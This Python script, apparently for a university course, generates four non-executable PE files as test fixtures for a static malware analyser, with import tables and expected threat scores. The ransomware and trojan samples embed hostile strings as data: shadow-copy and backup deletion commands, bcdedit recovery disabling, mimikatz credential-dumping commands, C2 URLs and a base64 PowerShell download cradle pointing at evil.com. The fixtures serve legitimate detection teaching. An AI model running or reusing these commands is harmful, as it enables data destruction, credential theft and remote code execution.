"""
generate_test_samples.py
Strathmore University - CNS 3104 - PE Threat Analyser

Generates four safe, non-executing PE32 files for academic demonstration.
Each file has a real Import Directory Table so pefile reads the APIs correctly.
These files CANNOT execute - they have no runnable code and cause no harm.

Steps:
    1. Save this file as generate_test_samples.py inside your project folder
    2. Open Command Prompt in that folder
    3. Run:  python generate_test_samples.py
    4. Four .exe files will appear in the test_samples/ folder
"""

import struct, os, hashlib, time, re

OUTPUT = "test_samples"
os.makedirs(OUTPUT, exist_ok=True)


def make_pe(dll_imports, extra_strings=None,
            timestamp=None, mitigations=True, section_name=".text"):
    if timestamp is None:
        timestamp = int(time.time())
    if extra_strings is None:
        extra_strings = []

    FILE_ALIGN = 0x200
    SEC_ALIGN  = 0x1000
    IMAGE_BASE = 0x00400000
    HDR_SIZE   = 0x400

    dll_chars = (0x0040 | 0x0100 | 0x4000) if mitigations else 0x0000

    dlls   = list(dll_imports.items())
    n_dlls = len(dlls)

    IID_SIZE       = 20
    iid_table_size = IID_SIZE * (n_dlls + 1)

    total_int_size = sum((len(apis) + 1) * 4 for _, apis in dlls)
    total_iat_size = total_int_size

    all_apis = []
    for dll_idx, (dll_name, apis) in enumerate(dlls):
        for api_name in apis:
            all_apis.append((dll_idx, api_name))

    hn_offsets = {}
    hn_data    = b""
    for dll_idx, api_name in all_apis:
        hn_offsets[(dll_idx, api_name)] = len(hn_data)
        entry = struct.pack("<H", 0) + api_name.encode("ascii") + b"\x00"
        if len(entry) % 2 != 0:
            entry += b"\x00"
        hn_data += entry

    dll_name_offsets = {}
    dll_name_data    = b""
    for dll_idx, (dll_name, _) in enumerate(dlls):
        dll_name_offsets[dll_idx] = len(dll_name_data)
        dll_name_data += dll_name.encode("ascii") + b"\x00"

    extra_data = b""
    for s in extra_strings:
        extra_data += s.encode("ascii", errors="replace") + b"\x00"
    while len(extra_data) % 4 != 0:
        extra_data += b"\x00"

    off_iid   = 0
    off_int   = off_iid + iid_table_size
    off_iat   = off_int + total_int_size
    off_hn    = off_iat + total_iat_size
    off_dlln  = off_hn  + len(hn_data)
    off_extra = off_dlln + len(dll_name_data)
    raw_size  = off_extra + len(extra_data)

    raw_size_aligned = ((raw_size + FILE_ALIGN - 1) // FILE_ALIGN) * FILE_ALIGN

    sec_virt_addr  = SEC_ALIGN
    import_dir_rva = sec_virt_addr + off_iid
    iat_size_val   = total_iat_size
    size_of_image  = sec_virt_addr + max(raw_size_aligned, SEC_ALIGN)

    sec     = bytearray(raw_size_aligned)
    int_off = off_int
    iat_off = off_iat

    for dll_idx, (dll_name, apis) in enumerate(dlls):
        iid_off      = off_iid + dll_idx * IID_SIZE
        int_rva      = sec_virt_addr + int_off
        iat_rva_d    = sec_virt_addr + iat_off
        dll_name_rva = sec_virt_addr + off_dlln + dll_name_offsets[dll_idx]

        for api_name in apis:
            hn_rva = sec_virt_addr + off_hn + hn_offsets[(dll_idx, api_name)]
            struct.pack_into("<I", sec, int_off, hn_rva)
            struct.pack_into("<I", sec, iat_off, hn_rva)
            int_off += 4
            iat_off += 4
        struct.pack_into("<I", sec, int_off, 0)
        struct.pack_into("<I", sec, iat_off, 0)
        int_off += 4
        iat_off += 4

        struct.pack_into("<IIIII", sec, iid_off,
                         int_rva, 0, 0, dll_name_rva, iat_rva_d)

    struct.pack_into("<IIIII", sec, off_iid + n_dlls * IID_SIZE, 0, 0, 0, 0, 0)

    sec[off_hn   : off_hn   + len(hn_data)]      = hn_data
    sec[off_dlln : off_dlln + len(dll_name_data)] = dll_name_data
    sec[off_extra: off_extra + len(extra_data)]   = extra_data

    dos = bytearray(64)
    struct.pack_into("<H", dos,  0, 0x5A4D)
    struct.pack_into("<H", dos, 60, 0x0040)

    coff = struct.pack("<HHIIIHH",
        0x014C, 1, timestamp, 0, 0, 0xE0, 0x0102)

    opt = struct.pack("<HBBIIIIIIIIIHHHHHHIIIIHHIIIIII",
        0x010B, 14, 0,
        0, raw_size_aligned, 0,
        0, 0, sec_virt_addr,
        IMAGE_BASE, SEC_ALIGN, FILE_ALIGN,
        6, 0, 0, 0, 6, 0, 0,
        size_of_image, HDR_SIZE, 0,
        2, dll_chars,
        0x100000, 0x1000,
        0x100000, 0x1000,
        0, 16
    )

    data_dirs = bytearray(16 * 8)
    struct.pack_into("<II", data_dirs,  1 * 8, import_dir_rva, iid_table_size)
    struct.pack_into("<II", data_dirs, 12 * 8, sec_virt_addr + off_iat, iat_size_val)

    sec_hdr = struct.pack("<8sIIIIIIHHI",
        section_name.encode("ascii")[:8].ljust(8, b"\x00"),
        raw_size, sec_virt_addr, raw_size_aligned, HDR_SIZE,
        0, 0, 0, 0, 0xC0000040)

    header = bytes(dos) + b"PE\x00\x00" + coff + opt + bytes(data_dirs) + sec_hdr
    header = header.ljust(HDR_SIZE, b"\x00")
    return header + bytes(sec)


def make_clean():
    return make_pe(
        dll_imports={
            "kernel32.dll": [
                "CreateFileA", "ReadFile", "WriteFile", "CloseHandle",
                "GetLastError", "ExitProcess", "GetModuleFileNameA",
                "HeapAlloc", "HeapFree", "GetProcessHeap",
                "GetCommandLineA", "LocalAlloc", "LocalFree",
                "SetFilePointer", "GetFileSize"
            ],
            "user32.dll": [
                "MessageBoxA", "GetWindowTextA", "FindWindowA",
                "ShowWindow", "UpdateWindow", "DefWindowProcA"
            ],
            "advapi32.dll": [
                "RegOpenKeyExA", "RegQueryValueExA", "RegCloseKey"
            ]
        },
        extra_strings=[
            "Hello, World!",
            "Application started successfully.",
            "Version 1.0.0",
            "Copyright 2024 Strathmore University",
            "C:\\Users\\User\\Documents\\output.txt",
            "Unable to open file.",
            "Operation completed."
        ],
        mitigations=True
    )


def make_suspicious():
    return make_pe(
        dll_imports={
            "kernel32.dll": [
                "CreateFileA", "WriteFile", "ReadFile", "CloseHandle",
                "GetTempPathA", "GetTempFileNameA",
                "IsDebuggerPresent", "GetTickCount", "Sleep",
                "CreateProcessA", "WaitForSingleObject",
                "VirtualAlloc", "VirtualProtect",
                "LoadLibraryA", "GetProcAddress"
            ],
            "advapi32.dll": [
                "RegSetValueExA", "RegCreateKeyExA", "RegOpenKeyExA",
                "RegDeleteValueA", "RegCloseKey"
            ],
            "ws2_32.dll": [
                "WSAStartup", "socket", "connect",
                "send", "recv", "closesocket", "WSACleanup"
            ],
            "shell32.dll": [
                "ShellExecuteA"
            ]
        },
        extra_strings=[
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
            "C:\\Windows\\Temp\\update.exe",
            "C:\\Windows\\System32\\svchost.exe",
            "http://192.168.1.100/update",
            "http://10.0.0.1/payload",
            "cmd.exe /c net user",
            "cmd.exe /c ipconfig /all",
            "taskkill /f /im",
            "User-Agent: Mozilla/5.0"
        ],
        mitigations=False
    )


def make_ransomware():
    return make_pe(
        dll_imports={
            "kernel32.dll": [
                "CreateFileA", "WriteFile", "ReadFile", "CloseHandle",
                "DeleteFileA", "MoveFileA", "MoveFileExA",
                "SetFileAttributesA", "GetFileAttributesA",
                "FindFirstFileA", "FindNextFileA", "FindClose",
                "GetLogicalDrives", "GetDriveTypeA",
                "CreateThread", "WaitForSingleObject",
                "IsDebuggerPresent", "GetTickCount", "Sleep",
                "VirtualAlloc", "VirtualProtect",
                "WinExec"
            ],
            "advapi32.dll": [
                "CryptAcquireContextA", "CryptGenKey", "CryptEncrypt",
                "CryptDecrypt", "CryptHashData", "CryptDeriveKey",
                "CryptExportKey", "CryptImportKey", "CryptDestroyKey",
                "CryptCreateHash", "CryptDestroyHash",
                "RegSetValueExA", "RegCreateKeyExA",
                "RegOpenKeyExA", "RegCloseKey"
            ],
            "ws2_32.dll": [
                "WSAStartup", "socket", "connect",
                "send", "recv", "closesocket"
            ],
            "shell32.dll": [
                "ShellExecuteA"
            ]
        },
        extra_strings=[
            "YOUR FILES HAVE BEEN ENCRYPTED",
            "All your documents, photos, databases and other important files",
            "have been encrypted with RSA-2048 and AES-256.",
            "The only way to recover your files is to buy the decryption key.",
            "Send 0.5 BTC to the following address:",
            "1BoatSLRHtKNngkdXEeobR76b53LETtpyT",
            "You have 72 hours to pay or your files will be permanently deleted.",
            "Contact: decrypt-help@protonmail.com",
            "vssadmin delete shadows /all /quiet",
            "bcdedit /set {default} recoveryenabled No",
            "bcdedit /set {default} bootstatuspolicy ignoreallfailures",
            "wbadmin delete catalog -quiet",
            "wmic shadowcopy delete",
            "http://decrypt-payment-portal.onion/pay",
            "http://ransom-tracker.onion/checkin",
            ".doc .docx .xls .xlsx .pdf .jpg .png .zip .rar .mp4 .sql .mdb",
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\WinUpdate32",
            "C:\\Windows\\Temp\\README_TO_DECRYPT.txt",
            "C:\\Windows\\Temp\\enc_key.bin",
            "powershell -encodedCommand cABvAHcAZQByAHMAaABlAGwAbAAgAC0AZQBuAGMAbwBkAGUAZABDAG8AbQBtAGEAbgBkACAAUwB0AGEAcgB0AC0AUAByAG8AYwBlAHMAcwAgAC0ARgBpAGwAZQBQAGEAdABoACAAJABlAG4AdgA6AFQARQBNAFAAXAB1AHAAZABhAHQAZQAuAGUAeABlAA=="
        ],
        timestamp=0,
        mitigations=False
    )


def make_trojan():
    return make_pe(
        dll_imports={
            "kernel32.dll": [
                "OpenProcess", "VirtualAllocEx", "WriteProcessMemory",
                "CreateRemoteThread", "ReadProcessMemory",
                "VirtualAlloc", "VirtualProtect", "VirtualFree",
                "LoadLibraryA", "LoadLibraryW", "GetProcAddress",
                "CreateProcessA", "CreateProcessW",
                "WaitForSingleObject", "CreateThread",
                "IsDebuggerPresent", "GetTickCount",
                "QueryPerformanceCounter", "Sleep",
                "GetComputerNameA", "GetSystemInfo",
                "GetTempPathA", "WinExec"
            ],
            "user32.dll": [
                "SetWindowsHookExA", "SetWindowsHookExW",
                "GetAsyncKeyState", "GetKeyState",
                "CallNextHookEx", "UnhookWindowsHookEx",
                "GetForegroundWindow", "GetWindowTextA",
                "GetClipboardData", "OpenClipboard", "CloseClipboard",
                "EmptyClipboard", "SetClipboardData"
            ],
            "advapi32.dll": [
                "OpenProcessToken", "LookupPrivilegeValueA",
                "AdjustTokenPrivileges", "ImpersonateLoggedOnUser",
                "RegSetValueExA", "RegCreateKeyExA", "RegOpenKeyExA",
                "OpenSCManagerA", "CreateServiceA", "StartServiceA",
                "GetUserNameA", "CheckRemoteDebuggerPresent"
            ],
            "ws2_32.dll": [
                "WSAStartup", "socket", "connect", "bind",
                "send", "recv", "WSASend", "WSARecv",
                "closesocket", "WSACleanup"
            ],
            "wininet.dll": [
                "InternetOpenA", "InternetConnectA",
                "HttpOpenRequestA", "HttpSendRequestA",
                "InternetReadFile", "InternetCloseHandle"
            ],
            "ntdll.dll": [
                "NtQueryInformationProcess", "NtCreateThreadEx",
                "NtUnmapViewOfSection", "RtlCreateUserThread"
            ]
        },
        extra_strings=[
            "http://command-control.attacker.net/gate.php",
            "http://185.220.101.45/panel/upload.php",
            "POST /exfil HTTP/1.1",
            "Authorization: Bearer ",
            "User-Agent: Windows-Update-Agent/1.0",
            "cmd.exe /c systeminfo",
            "cmd.exe /c ipconfig /all",
            "cmd.exe /c net user",
            "cmd.exe /c tasklist /v",
            "cmd.exe /c whoami /all",
            "cmd.exe /c netstat -an",
            "C:\\Windows\\Temp\\~keylog.dat",
            "C:\\Windows\\Temp\\~clip.dat",
            "KEYLOG_START",
            "CLIPBOARD_DATA:",
            "mimikatz",
            "sekurlsa::logonpasswords",
            "lsadump::sam",
            "privilege::debug",
            "SANDBOXIE", "VIRTUALBOX", "VMWARE",
            "WIRESHARK", "OLLYDBG", "PROCESSHACKER",
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Svchost32",
            "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon",
            "http://trojan-c2-backup.onion/gate",
            "cG93ZXJzaGVsbCAtTm9Qcm9maWxlIC1Ob25JbnRlcmFjdGl2ZSAtV2luZG93U3R5bGUgSGlkZGVuIC1FbmNvZGVkQ29tbWFuZCBJRVgoKE5ldy1PYmplY3QgTmV0LldlYkNsaWVudCkuRG93bmxvYWRTdHJpbmcoJ2h0dHA6Ly9ldmlsLmNvbS9wYXlsb2FkLnBzMScpKQ=="
        ],
        timestamp=1,
        mitigations=False
    )


SAMPLES = [
    ("clean_sample.exe",                make_clean,
     "Expected score:  0-15   Verdict: LIKELY BENIGN"),
    ("suspicious_sample.exe",           make_suspicious,
     "Expected score: 45-60   Verdict: SUSPICIOUS"),
    ("malicious_ransomware_sample.exe", make_ransomware,
     "Expected score: 75-90   Verdict: CRITICAL - Ransomware"),
    ("malicious_trojan_sample.exe",     make_trojan,
     "Expected score: 70-85   Verdict: HIGH/CRITICAL - Trojan/RAT"),
]


def main():
    print("=" * 62)
    print("  PE Threat Analyser - Test Sample Generator")
    print("  Strathmore University  |  CNS 3104")
    print("=" * 62)
    print()

    for filename, generator, expected in SAMPLES:
        data = generator()
        path = os.path.join(OUTPUT, filename)
        with open(path, "wb") as f:
            f.write(data)

        sha256  = hashlib.sha256(data).hexdigest()
        pe_off  = struct.unpack_from("<I", data, 60)[0]
        mz_ok   = data[:2] == b"MZ"
        pe_ok   = data[pe_off:pe_off+4] == b"PE\x00\x00"
        machine = struct.unpack_from("<H", data, pe_off+4)[0]
        ts      = struct.unpack_from("<I", data, pe_off+8)[0]
        strings = [m.group().decode("ascii")
                   for m in re.finditer(b"[\x20-\x7E]{6,}", data)]
        ok = mz_ok and pe_ok and machine == 0x014C

        print(f"  {'OK' if ok else 'FAIL'}  {filename}")
        print(f"        {expected}")
        print(f"        Size      : {len(data):,} bytes")
        print(f"        MZ={mz_ok}  PE={pe_ok}  Machine={hex(machine)}")
        print(f"        Timestamp : {ts}"
              f"{'  <- ANOMALY FLAG' if ts in (0, 1) else ''}")
        print(f"        Strings   : {len(strings)} found in binary")
        print(f"        SHA256    : {sha256[:44]}...")
        print()

    print("=" * 62)
    print(f"  All samples saved to ./{OUTPUT}/")
    print()
    print("  These files are NOT real malware.")
    print("  They contain API names and indicator strings only.")
    print("  They have NO executable code and CANNOT run.")
    print("=" * 62)


if __name__ == "__main__":
    main()